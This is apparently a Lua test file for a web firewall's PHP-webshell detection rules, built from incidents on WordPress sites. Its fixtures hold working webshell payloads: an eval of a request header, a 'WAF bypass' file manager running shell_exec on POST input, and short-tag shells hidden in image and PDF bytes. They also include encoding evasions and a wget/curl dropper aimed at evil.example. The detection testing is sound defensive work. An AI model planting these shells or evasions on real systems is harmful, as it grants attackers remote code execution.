-- Tests for rule 417 (rule_php_webshell_body_deep, WAF_PHP_WEBSHELL_BODY,
-- block since 2026-11-24, ban held): 404's PHP-source scorer over the whole body the edge read, when
-- 404's 2 KB head scored nothing.
--
-- The positives rebuild what passed the edge on the fleet:
--   * apolymanseisantoniou.gr (orion, 2026-11-15): a plugin-editor save
--     (admin-ajax action=edit-theme-plugin-file) whose newcontent carried, at
--     line 32 of the plugin, `$a = $_SERVER; … eval\n($a[\n$k]\n);` — an eval
--     of a request header. 404 read only the first 2 KB.
--   * zerooneoliveoil.gr (rigel, 2026-11-17): a file manager's cmd=put / the
--     shell's own editor saving "Simple File Manager - ULTIMATE ANTI-BLANK &
--     WAF BYPASS", whose comment header fills the first 2 KB.
-- The negatives: a legitimate plugin file of the same size (superglobals,
-- method calls named exec / system, literal includes), a large form with no
-- PHP at all (the raw gate), and 404 keeping a head hit for itself.

_G.ngx = {
  now           = function() return 1000 end,
  decode_base64 = function(_) return nil end,
  log           = function(_, _) end,
  ERR           = 0, WARN = 1, INFO = 2,
}

package.path = "configs/lua/?.lua;" .. package.path
local waf = require("cfm_waf")
local det = require("cfm_waf_detectors")

local fails = 0
local function check(cond, msg)
  if cond then return end
  fails = fails + 1
  io.stderr:write("FAIL: " .. msg .. "\n")
end

local function set_only(map)
  local snap = waf.get_config()
  for k, _ in pairs(snap) do
    if k:sub(1, 5) == "rule_" then waf.set_rule(k, "disabled") end
  end
  for k, m in pairs(map) do waf.set_rule(k, m) end
end

local function urlenc(s)
  return (s:gsub("[^%w%-_%.~]", function(c) return string.format("%%%02X", c:byte()) end))
end

local PLUGIN_HEAD = "<?php\n/**\n * Plugin Name: Call Now Button\n * Version: 1.4.13\n */\n" ..
  "if ( ! defined( 'ABSPATH' ) ) { exit; }\n" ..
  string.rep("define( 'CNB_SOME_CONSTANT', plugin_dir_path( __FILE__ ) ); // ordinary plugin code\n", 30)
local PLUGIN_TAIL = string.rep("add_action( 'init', 'cnb_init' ); // more plugin code\n", 20)
local INJECTION = [[
  $get_sidebar_amf = $_SERVER;
  $boolval_first = 'scandir';
  $get_sidebar_qy = 'HTTP_9C34C2E';
  if (isset($get_sidebar_amf[$get_sidebar_qy])) {
    eval
    ($get_sidebar_amf[
    $get_sidebar_qy]
    );
  }
]]
local SHELL = "13:17 09/11/2026<?php\n/**\n * Simple File Manager - ULTIMATE ANTI-BLANK & WAF BYPASS\n * Version: 3.1\n" ..
  string.rep(" * A long description of the tool, its features and its changelog.\n", 50) .. " */\n" ..
  "if (isset($_POST['cmd'])) { echo shell_exec($_POST['cmd']); }\n" ..
  "if (isset($_POST['code'])) { eval($_POST['code']); }\n"

local function editor_save(content)
  return "nonce=abc123&_wp_http_referer=%2Fwp-admin%2Fplugin-editor.php&newcontent=" .. urlenc(content) ..
         "&action=edit-theme-plugin-file&file=call-now-button%2Fcall-now-button.php&plugin=call-now-button%2Fcall-now-button.php"
end
local function req(body, uri, ct)
  return { uri = uri or "/wp-admin/admin-ajax.php", args = "", method = "POST", raw_uri = uri or "/wp-admin/admin-ajax.php",
           host = "apolymanseisantoniou.gr", ip = "121.127.46.187",
           headers = { host = "apolymanseisantoniou.gr", ["content-type"] = ct or "application/x-www-form-urlencoded; charset=UTF-8",
                       ["user-agent"] = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/154.0.0.0 Safari/537.36" },
           body = body, cookie = "wordpress_logged_in_x=a%7Cb" }
end
local function fires(c, label, rid, tag_prefix)
  local hit, reason, _, action, _, got = waf.check(c)
  check(hit == true and got == rid, label .. " — rule " .. rid .. " (got " .. tostring(got) .. " " .. tostring(reason) .. ")")
  if tag_prefix then
    check(type(reason) == "string" and reason:sub(1, #tag_prefix) == tag_prefix,
          label .. " — reason " .. tag_prefix .. "… (got " .. tostring(reason) .. ")")
  end
  return action
end
local function clean(c, label)
  local hit, reason, _, _, _, rid = waf.check(c)
  check(not (hit == true and (rid == 417 or rid == 404)), label .. " — must not fire 404/417 (got " .. tostring(reason) .. ")")
end

-- ── Shipped configuration ──────────────────────────────────────────────────
check(waf.get_config().rule_php_webshell_body_deep == "block", "417 ships block")
check(fires(req(editor_save(PLUGIN_HEAD .. INJECTION .. PLUGIN_TAIL)), "defaults: the orion plugin-editor save", 417,
            "WAF_PHP_WEBSHELL_BODY:DEEP_RAW_EVAL") == "block", "defaults: block")
check(waf.get_config().rule_upload_content_deep == "block", "415 ships block")

set_only({ rule_php_webshell_body = "challenge_v2", rule_php_webshell_body_deep = "logonly" })

-- ── What passed the edge ───────────────────────────────────────────────────
-- The 404 head alone misses both (this is the gap).
check(det.detect_php_webshell_body(editor_save(PLUGIN_HEAD .. INJECTION .. PLUGIN_TAIL),
      { ["content-type"] = "application/x-www-form-urlencoded" }) == nil, "the 2 KB head alone misses the editor save")
fires(req(editor_save(PLUGIN_HEAD .. INJECTION .. PLUGIN_TAIL)), "plugin-editor save, eval of a header at line 32", 417, "WAF_PHP_WEBSHELL_BODY:DEEP_")
fires(req("action=mk_file_folder_manager&cmd=put&target=l1_QS50eHQ&content=" .. urlenc(SHELL)),
      "file manager cmd=put of the ANTI-BLANK shell", 417, "WAF_PHP_WEBSHELL_BODY:DEEP_")
fires(req("content=" .. urlenc(SHELL) .. "&save=1", "/sag.php"), "the shell's own editor saving itself", 417, "WAF_PHP_WEBSHELL_BODY:DEEP_")
-- Double-encoded `<?` / `$_` still pass the raw gate (%25…).
fires(req("content=" .. urlenc(urlenc(SHELL)) .. "&save=1", "/sag.php"), "double-encoded body", 417, "WAF_PHP_WEBSHELL_BODY:DEEP_")
-- A JSON body (a REST save) too.
fires(req('{"content":"' .. (string.rep("x", 2500) .. "<?php if(isset($_POST[\\\"c\\\"])){eval($_POST[\\\"c\\\"]);}") .. '"}',
          "/wp-json/x/v1/save", "application/json"), "JSON body, PHP past 2 KB", 417, "WAF_PHP_WEBSHELL_BODY:DEEP_")

-- JSON escapes, as json_decode hands them to the app (review 2026-11-17).
fires(req('{"content":"' .. string.rep("x", 2500) ..
          '\\u003c?php if(isset(\\u0024_POST[\\u0022c\\u0022])){eval\\u0028\\u0024_POST[\\u0022c\\u0022]);}"}',
          "/wp-json/x/v1/save", "application/json"), "JSON body with \\u00XX escapes", 417, "WAF_PHP_WEBSHELL_BODY:DEEP_")
-- `<` raw, `?` encoded, no superglobal: the gate's %3 must let it through.
fires(req("note=" .. string.rep("x", 2500) .. "&content=<%3Fphp eval(base64_decode(%22ZWNobyAx%22));"),
      "<%3Fphp with no superglobal", 417, "WAF_PHP_WEBSHELL_BODY:DEEP_")
-- A multipart TEXT field (a save form posted as multipart), past 2 KB.
fires(req("--b\r\nContent-Disposition: form-data; name=\"pad\"\r\n\r\n" .. string.rep("x", 3000) ..
          "\r\n--b\r\nContent-Disposition: form-data; name=\"content\"\r\n\r\n" .. SHELL .. "\r\n--b--\r\n",
          "/sag.php", "multipart/form-data; boundary=b"), "multipart text field", 417, "WAF_PHP_WEBSHELL_BODY:DEEP_")

-- Fourth review (2026-11-17).
-- A short multipart save: 404 never reads multipart, so 417 reads it at any size.
fires(req("--b\r\nContent-Disposition: form-data; name=\"content\"\r\n\r\n<?php system($_GET['c']); ?>\r\n--b--\r\n",
          "/sag.php", "multipart/form-data; boundary=b"), "short multipart text field", 417, "WAF_PHP_WEBSHELL_BODY:DEEP_")
-- The boundary on a second Content-Type line (PHP gets the lines joined).
do
  local c = req("--b\r\nContent-Disposition: form-data; name=\"content\"\r\n\r\n" .. SHELL .. "\r\n--b--\r\n", "/sag.php")
  c.headers["content-type"] = { "multipart/form-data", "boundary=b" }
  fires(c, "multipart, boundary on a second Content-Type line", 417, "WAF_PHP_WEBSHELL_BODY:DEEP_")
end
-- `$%5FPOST`: the underscore encoded, no `<?`.
fires(req("note=" .. string.rep("x", 2500) .. "&code=eval(base64_decode($%5FPOST[z]));"),
      "$%5FPOST past 2 KB", 417, "WAF_PHP_WEBSHELL_BODY:DEEP_")
-- Two global callables score 6 with no `<?` and no `$_`.
fires(req("note=" .. string.rep("x", 2500) .. "&code=eval(gzinflate(x));system(y);"),
      "two callables past 2 KB", 417, "WAF_PHP_WEBSHELL_BODY:DEEP_")
-- 404's head pass does not decode JSON escapes (that is 417's burn-in).
check(det.detect_php_webshell_body('{"c":"\\u003c?php system(\\u0024_GET[1]);"}',
      { ["content-type"] = "application/json" }) == nil, "404 head: JSON escapes not decoded")
check(det.detect_php_webshell_body('{"c":"\\u003c?php system(\\u0024_GET[1]);"}',
      { ["content-type"] = "application/json" }, 32768) ~= nil, "417: JSON escapes decoded")
-- A short urlencoded body with no PHP: the gate keeps it out, nothing fires.
clean(req("name=Maria&email=m%40example.gr&msg=Hello%20there"), "short ordinary form")

-- Fifth review (2026-11-17).
-- `multipart/form-data` in a Content-Type PARAMETER: PHP reads the body as
-- urlencoded (media type), so 404 reads it too (it hid from both before).
do
  local c = req("content=" .. urlenc("<?php system($_GET['c']);"))
  c.headers["content-type"] = "application/x-www-form-urlencoded; x=multipart/form-data"
  fires(c, "multipart/form-data in a CT parameter", 404, "WAF_PHP_WEBSHELL_BODY:")
end
-- assert( + popen( score 6 with no `<?` / `$_`: the early-out no longer drops them.
check(det.detect_php_webshell_body("x=assert($a);popen($b,'r');", { ["content-type"] = "text/plain" }) == "RAW_ASSERT",
      "assert + popen reach the scorer")
-- A multipart field is read as PHP hands it to the app: not percent-decoded.
clean(req("--b\r\nContent-Disposition: form-data; name=\"log\"\r\n\r\n%3C%3Fphp system(%24_GET[1]);\r\n--b--\r\n",
          "/contact", "multipart/form-data; boundary=b"), "percent-escapes in a multipart field")
-- A short urlencoded body 404 already read is not scored again by 417.
check(det.php_body_head_blind("a=1&b=2", { ["content-type"] = "application/x-www-form-urlencoded" }) == false,
      "short urlencoded body: 404 read it")
check(det.php_body_head_blind("--b\r\n", { ["content-type"] = "multipart/form-data; boundary=b" }) == true,
      "multipart: 404 could not read it")
check(det.php_body_head_blind('{"a":"\\u003c"}', { ["content-type"] = "application/json" }) == true,
      "JSON with escapes: 404 could not read it")
do
  set_only({ rule_php_webshell_body = "challenge_v2", rule_php_webshell_body_deep = "logonly" })
  local called = 0
  local orig = det.detect_php_webshell_body
  det.detect_php_webshell_body = function(b, h, cl, f) if cl then called = called + 1 end; return orig(b, h, cl, f) end
  waf.check(req("name=Maria&msg=system+update+tonight"))
  det.detect_php_webshell_body = orig
  check(called == 0, "417 skips a short body 404 read (got " .. called .. " deep calls)")
end

-- Sixth review: `\n` / `\"` change nothing 404 read; a short JSON body with a
-- \u00 escape reaches 417 through cfm_waf's call site.
check(det.php_body_head_blind('{"t":"a\\nb \\"q\\""}', { ["content-type"] = "application/json" }) == false,
      "JSON with only \\n / \\\" escapes: 404 read it")
fires(req('{"c":"\\u003c?php system(\\u0024_GET[1]);"}', "/wp-json/x/v1/save", "application/json"),
      "short JSON body with \\u00 escapes", 417, "WAF_PHP_WEBSHELL_BODY:DEEP_")

-- ── 404 disabled: 417 still runs on its own ───────────────────────────────
set_only({ rule_php_webshell_body = "disabled", rule_php_webshell_body_deep = "logonly" })
fires(req(editor_save(PLUGIN_HEAD .. INJECTION .. PLUGIN_TAIL)), "404 disabled, 417 alone", 417, "WAF_PHP_WEBSHELL_BODY:DEEP_")
set_only({ rule_php_webshell_body = "challenge_v2", rule_php_webshell_body_deep = "logonly" })

-- ── 404 keeps a head hit; 417 then stays silent ────────────────────────────
fires(req(editor_save("<?php eval($_POST['c']); ?>" .. PLUGIN_TAIL .. INJECTION)), "eval in the head", 404, "WAF_PHP_WEBSHELL_BODY:RAW_")

-- ── Legitimate ─────────────────────────────────────────────────────────────
local LEGIT = PLUGIN_HEAD ..
  "  $ref = isset( $_SERVER['HTTP_REFERER'] ) ? esc_url_raw( wp_unslash( $_SERVER['HTTP_REFERER'] ) ) : '';\n" ..
  "  $this->db->exec( $sql );\n  $runner::system( $cmd );\n  include __DIR__ . '/includes/admin.php';\n" ..
  "  require_once 'class-cnb.php';\n  function exec_report( $x ) { return $x; }\n" .. PLUGIN_TAIL
clean(req(editor_save(LEGIT)), "a legitimate plugin file saved through the editor")
local FORM = "title=" .. urlenc(string.rep("Ένα μεγάλο κείμενο άρθρου με <b>HTML</b> και λίστες. ", 120)) .. "&status=publish"
clean(req(FORM, "/wp-admin/post.php"), "a large post form with HTML, no PHP")
clean(req("data=" .. string.rep("a", 30000), "/x"), "a large plain body (raw gate)")
-- A multipart FILE part is 402 / 415's, never this rule's.
clean(req("--b\r\nContent-Disposition: form-data; name=\"x\"; filename=\"a.txt\"\r\n\r\n" .. string.rep("x", 3000) ..
          "<?php eval($_POST['c']);\r\n--b--\r\n", "/x", "multipart/form-data; boundary=b"), "multipart file part")
-- Markers spread over separate ordinary fields do not add up.
clean(req("--b\r\nContent-Disposition: form-data; name=\"a\"\r\n\r\nThe $_GET array holds the query.\r\n" ..
          "--b\r\nContent-Disposition: form-data; name=\"b\"\r\n\r\n<?xml version=\"1.0\"?><x/>" .. string.rep(" ", 2500) .. "\r\n" ..
          "--b\r\nContent-Disposition: form-data; name=\"c\"\r\n\r\nWe exec( nothing here.\r\n--b--\r\n",
          "/ticket", "multipart/form-data; boundary=b"), "multipart: markers across fields")
-- A large urlencoded body with only %20 / %2F / %3D escapes stays out of the gate.
check(det.detect_php_webshell_body("q=" .. string.rep("a%20b%2Fc%3Dd%3A", 2000),
      { ["content-type"] = "application/x-www-form-urlencoded" }, 32768) == nil, "%20/%2F/%3D-only body: gate closed")
-- A multipart form of ordinary text (a contact form with an attachment-less body).
clean(req("--b\r\nContent-Disposition: form-data; name=\"msg\"\r\n\r\n" .. string.rep("Γεια σας, θα ήθελα πληροφορίες. ", 150) ..
          "\r\n--b--\r\n", "/contact", "multipart/form-data; boundary=b"), "multipart text form, no PHP")

-- ── Order: 417 runs late, so the logonly body rules keep their headline ────
-- cfm.lua pushes the headline hit alone. At step 15, 417 took the headline
-- (and the push) of a wget || curl dropper from 331, a burn-in rule; it now
-- runs after every rule but 612 and 530 and shows in also_rule_ids.
do
  waf.set_rule("rule_shell_write_exec", "logonly")  -- at block 331 ends evaluation before 417
  local dropper = "<?php\n" .. string.rep("// padding line of a dropper script\n", 80) ..
    "if(isset($_GET[\"x\"])){ $u=\"http://evil.example/a.txt\"; @system(\"wget -q $u -O /tmp/a.php || curl -s -o /tmp/a.php $u\"); }\n"
  local engine = dofile("scripts/tests/waf_engine_stub.lua")
  engine.finds({ { "wget -q", 331, "FETCH_TO_EXEC" } }) -- it has no Lua
  local hit, reason, _, _, hits, rid = waf.check(req("action=put&content=" .. urlenc(dropper)))
  engine.says({})
  check(hit == true and rid == 331, "dropper: 331 keeps the headline (got " .. tostring(rid) .. " " .. tostring(reason) .. ")")
  local also = waf.also_rule_ids(hits, rid) or {}
  local seen = false
  for _, id in ipairs(also) do if id == 417 then seen = true end end
  check(seen, "dropper: 417 in also_rule_ids")
  waf.set_rule("rule_shell_write_exec", "disabled")
  -- Source order: 417's record sits after 331's and the 43x scanners, before 612's.
  local f = assert(io.open("configs/lua/cfm_waf.lua")); local src = f:read("*a"); f:close()
  local at417 = src:find("RULE_IDS.rule_php_webshell_body_deep", 1, true)
  local at331 = src:find("RULE_IDS.rule_shell_write_exec", 1, true)
  local at43x = src:find("RULE_IDS.rule_php_char_pool_obfuscation", 1, true)
  local at612 = src:find("RULE_IDS.rule_fetch_metadata_missing", 1, true)
  check(at417 and at331 and at43x and at612 and at331 < at417 and at43x < at417 and at417 < at612,
        "417 runs after 331 / 431 and before 612")
end

-- ── Rule 415's tag names the file's extension (its burn-in needed it) ─────
do
  local function mp(fname, data)
    return "--b\r\nContent-Disposition: form-data; name=\"f\"; filename=\"" .. fname ..
           "\"\r\nContent-Type: text/plain\r\n\r\n" .. data .. "\r\n--b--\r\n"
  end
  local H = { ["content-type"] = "multipart/form-data; boundary=b" }
  local pad = string.rep("13:17 09/11/2026", 200)  -- the krs.php / tig.php padding
  check(det.detect_upload_content_deep(mp("A.txt", pad .. "<?php echo 1;"), H) == "UPLOAD_PHP_TAG_DEEP:txt", "415 tag: .txt")
  check(det.detect_upload_content_deep(mp("Photo.JPG", pad .. "<?php echo 1;"), H) == "UPLOAD_PHP_TAG_DEEP:jpg", "415 tag: lowercased")
  check(det.detect_upload_content_deep(mp("noext", pad .. "<?php echo 1;"), H) == "UPLOAD_PHP_TAG_DEEP:none", "415 tag: no extension")
  check(det.detect_upload_content_deep(mp("a.verylongextension", pad .. "<?php echo 1;"), H) == "UPLOAD_PHP_TAG_DEEP:verylong", "415 tag: capped at 8")
  check(det.detect_upload_content_deep(mp("a.p-h.p", pad .. "<?php echo 1;"), H) == "UPLOAD_PHP_TAG_DEEP:p", "415 tag: last segment, alnum only")
end

-- ── 415 on Roundcube's attachment upload (2026-12-19): a binary file's
-- short-tag-only match is chance there (a PDF blocked three times on
-- 2026-12-18); everywhere else, and for <?php, 415 is unchanged
do
  local function mp(fname, data, n2, d2)
    local s = "--b\r\nContent-Disposition: form-data; name=\"_file[]\"; filename=\"" .. fname ..
           "\"\r\nContent-Type: application/octet-stream\r\n\r\n" .. data .. "\r\n"
    if n2 then
      s = s .. "--b\r\nContent-Disposition: form-data; name=\"g\"; filename=\"" .. n2 ..
          "\"\r\nContent-Type: application/octet-stream\r\n\r\n" .. d2 .. "\r\n"
    end
    return s .. "--b--\r\n"
  end
  local H = { ["content-type"] = "multipart/form-data; boundary=b" }
  local D = det.detect_upload_content_deep
  local RC, RCA, WH = "/cpsess1029112019/3rdparty/roundcube/", "_task=mail&_from=compose&_id=1&_uploadid=u1&_action=upload", "webmail.example.gr"
  local noise = string.rep("x", 3000)
  -- chance bytes in binary formats, on Roundcube's upload: no hit
  for name, head in pairs({ pdf = "%PDF-1.7\n", jpg = "\255\216\255\224", png = "\137PNG\r\n", gif = "GIF89a",
                            doc = "\208\207\017\224", mp4 = "\0\0\0\24ftypisom", rtf = "{\\rtf1" }) do
    check(D(mp("a." .. name, head .. noise .. "<? echo $a; ?>" .. noise), H, RC .. "?" .. RCA, RCA, WH) == nil, "415 webmail: chance short tag in " .. name)
  end
  check(D(mp("a.pdf", "%PDF-1.7\n" .. noise .. "<? echo $a; ?>"), H, RC, "_action=upload&_task=mail", WH) == nil, "415 webmail: _action first")
  -- the same PDF anywhere else, or Roundcube without the upload action: as before
  check(D(mp("a.pdf", "%PDF-1.7\n" .. noise .. "<? echo $a; ?>"), H) == "UPLOAD_PHP_TAG_DEEP:pdf", "415: no path, as before")
  check(D(mp("a.pdf", "%PDF-1.7\n" .. noise .. "<? echo $a; ?>"), H, "/upload.php", RCA, WH) == "UPLOAD_PHP_TAG_DEEP:pdf", "415: another path")
  check(D(mp("a.pdf", "%PDF-1.7\n" .. noise .. "<? echo $a; ?>"), H, RC, "_action=uploadx", WH) == "UPLOAD_PHP_TAG_DEEP:pdf", "415: another action")
  check(D(mp("a.pdf", "%PDF-1.7\n" .. noise .. "<? echo $a; ?>"), H, RC, "x_action=upload", WH) == "UPLOAD_PHP_TAG_DEEP:pdf", "415: _action inside another parameter")
  check(D(mp("a.pdf", "%PDF-1.7\n" .. noise .. "<? echo $a; ?>"), H, "/cpsess1/x/roundcube/", RCA, WH) == "UPLOAD_PHP_TAG_DEEP:pdf", "415: not 3rdparty/roundcube")
  -- third review: only on a cPanel proxy host, and on the raw path exactly
  local PDFC = mp("a.pdf", "%PDF-1.7\n" .. noise .. "<? echo $a; ?>")
  check(D(PDFC, H, RC, RCA, "shop.example.gr") == "UPLOAD_PHP_TAG_DEEP:pdf", "415: Roundcube's path on an ordinary vhost")
  check(D(PDFC, H, RC, RCA, nil) == "UPLOAD_PHP_TAG_DEEP:pdf", "415: no host")
  check(D(PDFC, H, RC, RCA, "cpanel.example.gr") == nil, "415 webmail: a cpanel. proxy host")
  for _, raw in ipairs({ "/x/up.php/..%2f..%2fcpsess1/3rdparty/roundcube/", "/cpsess1/3rdparty/roundcube/../../x/up.php",
                         "/cpsess1/3rdparty//roundcube/", "/cpsess1/3rdparty/roundcube/./", "/CPSESS1/3rdparty/roundcube/",
                         "/cpsess1/3rdparty/roundcube%2f", "/cpsess1/3rdparty/roundcube/%2e%2e/%2e%2e/x/up.php",
                         "/cpsess1/3rdparty/roundcube//x/up.php" }) do
    check(D(PDFC, H, raw, RCA, WH) == "UPLOAD_PHP_TAG_DEEP:pdf", "415: raw path " .. raw)
  end
  check(D(PDFC, H, nil, RCA, WH) == "UPLOAD_PHP_TAG_DEEP:pdf", "415: no raw path")
  -- on Roundcube too: a text file, and <?php, still count
  check(D(mp("a.txt", noise .. "<? echo $a; ?>"), H, RC .. "?" .. RCA, RCA, WH) == "UPLOAD_PHP_TAG_DEEP:txt", "415 webmail: a text file")
  check(D(mp("a.pdf", "%PDF-1.7\n" .. noise .. "<?php echo 1;"), H, RC .. "?" .. RCA, RCA, WH) == "UPLOAD_PHP_TAG_DEEP:pdf", "415 webmail: <?php")
  -- the independent reviews' shells, off Roundcube: every one blocks
  for _, sh in ipairs({
    "\255\216\255\224" .. noise .. "<?$a=$_COOKIE;$a[0]($a[1]);",
    "\255\216\255\224" .. noise .. "<? /**/ $a=$_COOKIE;$a[0]($a[1]);",
    "\255\216\255\224" .. noise .. "<?=`{${'HTTP_X'}}`;$h=getallheaders();echo`{$h['x']}`?>",
    "GIF89a<?$c=getenv('HTTP_X');echo`$c`;?>",
    "GIF89a" .. noise .. "<?$f='sys'.'tem';$f(getenv('HTTP_X'));",
    "%PDF-1.7\n" .. noise .. "<?$h=getallheaders();$h['a']($h['b']);",
  }) do
    check(D(mp("a.jpg", sh), H, "/wp-admin/admin-ajax.php", "action=x") ~= nil, "415: a short-tag shell blocks: " .. sh:sub(-40))
  end
  check(D(mp("a", "\255\216\255\224" .. noise, "evil.jpg ", "\255\216\255\224" .. noise .. "<? $a=$_COOKIE;$a[0]($a[1]);"), H)
        == "UPLOAD_PHP_TAG_DEEP:none", "415: a decoy file, the shell under a trailing-space name")

  -- WordPress's media upload (2026-12-21, beprincess.gr): a binary file whose
  -- short tag runs into non-text bytes (chance bytes in compressed data, as in
  -- the 40 chance hits in 4 GB of random WebP parts) does not count.
  local WP, WEBP = "/wp-admin/async-upload.php", "RIFF\0\0\0\0WEBPVP8 "
  -- the shape WordPress's uploader (plupload) sends: a logged-in cookie, a
  -- _wpnonce field, the file in the async-upload field
  local HW = { ["content-type"] = "multipart/form-data; boundary=b",
               ["cookie"] = "wordpress_logged_in_0123abcd=admin%7C1%7Cx; wp-settings-1=x" }
  local function mpw(fname, data, field, nonce)
    local s = ""
    if nonce ~= false then
      s = "--b\r\nContent-Disposition: form-data; name=\"_wpnonce\"\r\n\r\n0a1b2c3d4e\r\n"
    end
    s = s .. "--b\r\nContent-Disposition: form-data; name=\"action\"\r\n\r\nupload-attachment\r\n"
    return s .. "--b\r\nContent-Disposition: form-data; name=\"" .. (field or "async-upload") .. "\"; filename=\"" .. fname ..
           "\"\r\nContent-Type: application/octet-stream\r\n\r\n" .. data .. "\r\n--b--\r\n"
  end
  local chance = { "<?BUh(8N\143\200", "<?=(\143[2\200", "<?G7x(\144\145", "<?$ey`:\150\151", "<?=v;}Hz\200" }
  for _, c in ipairs(chance) do
    local f = mpw("photo.webp", WEBP .. noise .. c .. noise)
    check(D(f, HW, WP, "", "shop.example.gr") == nil, "415 wp media: chance short tag " .. c:gsub("[^%g]", "."))
    check(D(f, HW, "/blog/wp-admin/async-upload.php", "", "shop.example.gr") == nil, "415 wp media: under one directory")
    check(D(f, HW, "/wp-admin/admin-ajax.php", "action=upload", "shop.example.gr") == "UPLOAD_PHP_TAG_DEEP:webp",
          "415: the same file on another endpoint")
  end
  check(D(mpw("photo.jpg", "\255\216\255\224" .. noise .. "<?G7x(\144" .. noise), HW, WP .. "?x=1", "x=1") == nil,
        "415 wp media: a jpg, query on the raw path")
  -- what still counts there: every review shell, <?php, a text file, a
  -- non-media extension, a path that is not WordPress's exactly
  for _, sh in ipairs({
    "\255\216\255\224" .. noise .. "<?$a=$_COOKIE;$a[0]($a[1]);",
    "\255\216\255\224" .. noise .. "<? /**/ $a=$_COOKIE;$a[0]($a[1]);",
    "\255\216\255\224" .. noise .. "<?=`{${'HTTP_X'}}`;$h=getallheaders();echo`{$h['x']}`?>",
    "GIF89a<?$c=getenv('HTTP_X');echo`$c`;?>",
    "GIF89a" .. noise .. "<?$f='sys'.'tem';$f(getenv('HTTP_X'));",
    "%PDF-1.7\n" .. noise .. "<?$h=getallheaders();$h['a']($h['b']);",
    "\255\216\255\224" .. noise .. "<? include $_GET[f]; ?>" .. "\255\254",
    "\255\216\255\224" .. noise .. "<?=`$_GET[c]`?>" .. "\255\254\253",
    WEBP .. noise .. "<?G7x(\144" .. noise .. "<?$x=$_POST;$x[0]($x[1]);" .. "\255",
  }) do
    check(D(mpw("a.jpg", sh), HW, WP, "") ~= nil, "415 wp media: a short-tag shell blocks: " .. sh:sub(-30):gsub("[^%g ]", "."))
  end
  check(D(mpw("a.webp", WEBP .. noise .. "<?php echo 1;"), HW, WP, "") == "UPLOAD_PHP_TAG_DEEP:webp", "415 wp media: <?php")
  check(D(mpw("a.txt", noise .. "<?G7x(\144"), HW, WP, "") == "UPLOAD_PHP_TAG_DEEP:txt", "415 wp media: a text file")
  check(D(mpw("a.php", WEBP .. noise .. "<?G7x(\144"), HW, WP, "") == "UPLOAD_PHP_TAG_DEEP:php", "415 wp media: a .php name")
  check(D(mpw("a.phtml", WEBP .. noise .. "<?G7x(\144"), HW, WP, "") == "UPLOAD_PHP_TAG_DEEP:phtml", "415 wp media: a .phtml name")
  local CH = mpw("a.webp", WEBP .. noise .. "<?G7x(\144" .. noise)
  for _, raw in ipairs({ "/a/b/wp-admin/async-upload.php", "/wp-admin/async-upload.php/", "/wp-admin//async-upload.php",
                         "/wp-admin/x/../async-upload.php", "/wp-admin/async-upload.php%00", "/wp%2dadmin/async-upload.php",
                         "/WP-ADMIN/async-upload.php", "/x.php/wp-admin/async-upload.php", "/wp-admin/async-upload.phpx" }) do
    check(D(CH, HW, raw, "") == "UPLOAD_PHP_TAG_DEEP:webp", "415: raw path " .. raw)
  end
  check(D(CH, HW, nil, "") == "UPLOAD_PHP_TAG_DEEP:webp", "415: no raw path")
  -- review 2026-12-21: only in WordPress's own upload shape
  local CHB = WEBP .. noise .. "<?G7x(\144" .. noise
  check(D(mpw("a.webp", CHB), H, WP, "") == "UPLOAD_PHP_TAG_DEEP:webp", "415 wp media: no logged-in cookie")
  check(D(mpw("a.webp", CHB), { ["content-type"] = HW["content-type"], ["cookie"] = "wordpress_test_cookie=1" }, WP, "")
        == "UPLOAD_PHP_TAG_DEEP:webp", "415 wp media: another WordPress cookie")
  check(D(mpw("a.webp", CHB, nil, false), HW, WP, "") == "UPLOAD_PHP_TAG_DEEP:webp", "415 wp media: no _wpnonce field")
  check(D(mpw("a.webp", CHB, "file"), HW, WP, "") == "UPLOAD_PHP_TAG_DEEP:webp", "415 wp media: file in another field")
  -- Roundcube's waiver now also needs a file with no shell-like statement
  check(D(mp("a.pdf", "%PDF-1.7\n" .. noise .. "<?$a=$_COOKIE;$a[0]($a[1]);"), H, RC .. "?" .. RCA, RCA, WH)
        == "UPLOAD_PHP_TAG_DEEP:pdf", "415 webmail: a shell-like short tag in a PDF")
  -- cost: a part of printable openers fails closed after 64, quickly
  do
    local t0 = os.clock()
    for _ = 1, 5 do
      check(D(mpw("a.webp", WEBP .. string.rep("<?$a; ", 3000)), HW, WP, "") ~= nil, "415 wp media: 3000 openers count")
      D(mpw("a.webp", WEBP .. string.rep("<?$a" .. string.rep("b", 250) .. "\255", 60) .. "<?G7x(\144"), HW, WP, "")
    end
    check(os.clock() - t0 < 1.0, "415 wp media: opener reads stay cheap")
  end
end

-- ── 415 / 417 are block with their bans held, so they run late: an armed
-- block rule recorded after their old place (332, WAF_RCE, step 60d) still
-- owns the headline and the ban (promotion 2026-11-24).
do
  set_only({ rule_php_code_args = "block", rule_upload_content_deep = "block",
             rule_php_webshell_body = "challenge_v2", rule_php_webshell_body_deep = "block" })
  -- 332 has no Lua: cfm-edge's engine says it
  dofile("scripts/tests/waf_engine_stub.lua").says(function(e)
    return { e.query:find("file_put_contents", 1, true) and { 332, "OPEN" } or nil }
  end)
  local q = "x=" .. urlenc("file_put_contents('a.php','<?php system($_GET[c]);')")
  -- 415: a .png carrying <?php past 402's head (the novamotors.sa Bricksforge upload).
  local c = req("--b\r\nContent-Disposition: form-data; name=\"f\"; filename=\"x.png\"\r\nContent-Type: image/png\r\n\r\n" ..
                string.rep("\137PNG", 1000) .. "<?php system($_GET[c]); ?>\r\n--b--\r\n",
                "/wp-json/bricksforge/v1/form_file_upload", "multipart/form-data; boundary=b")
  local hit, reason, _, action, _, rid = waf.check(c)
  check(hit and rid == 415 and action == "block", "415 alone blocks (got " .. tostring(rid) .. " " .. tostring(reason) .. ")")
  c.args = q; c.raw_uri = c.uri .. "?" .. q
  hit, reason, _, action, _, rid = waf.check(c)
  check(hit and rid == 332, "415 + an armed 332: 332 owns the headline (got " .. tostring(rid) .. " " .. tostring(reason) .. ")")
  -- 417: the orion plugin-editor save.
  local e = req(editor_save(PLUGIN_HEAD .. INJECTION .. PLUGIN_TAIL))
  hit, reason, _, action, _, rid = waf.check(e)
  check(hit and rid == 417 and action == "block", "417 alone blocks (got " .. tostring(rid) .. " " .. tostring(reason) .. ")")
  e.args = q; e.raw_uri = e.uri .. "?" .. q
  hit, reason, _, action, _, rid = waf.check(e)
  check(hit and rid == 332, "417 + an armed 332: 332 owns the headline (got " .. tostring(rid) .. " " .. tostring(reason) .. ")")
  -- The code-editor / installer endpoints every body-PHP rule stands down
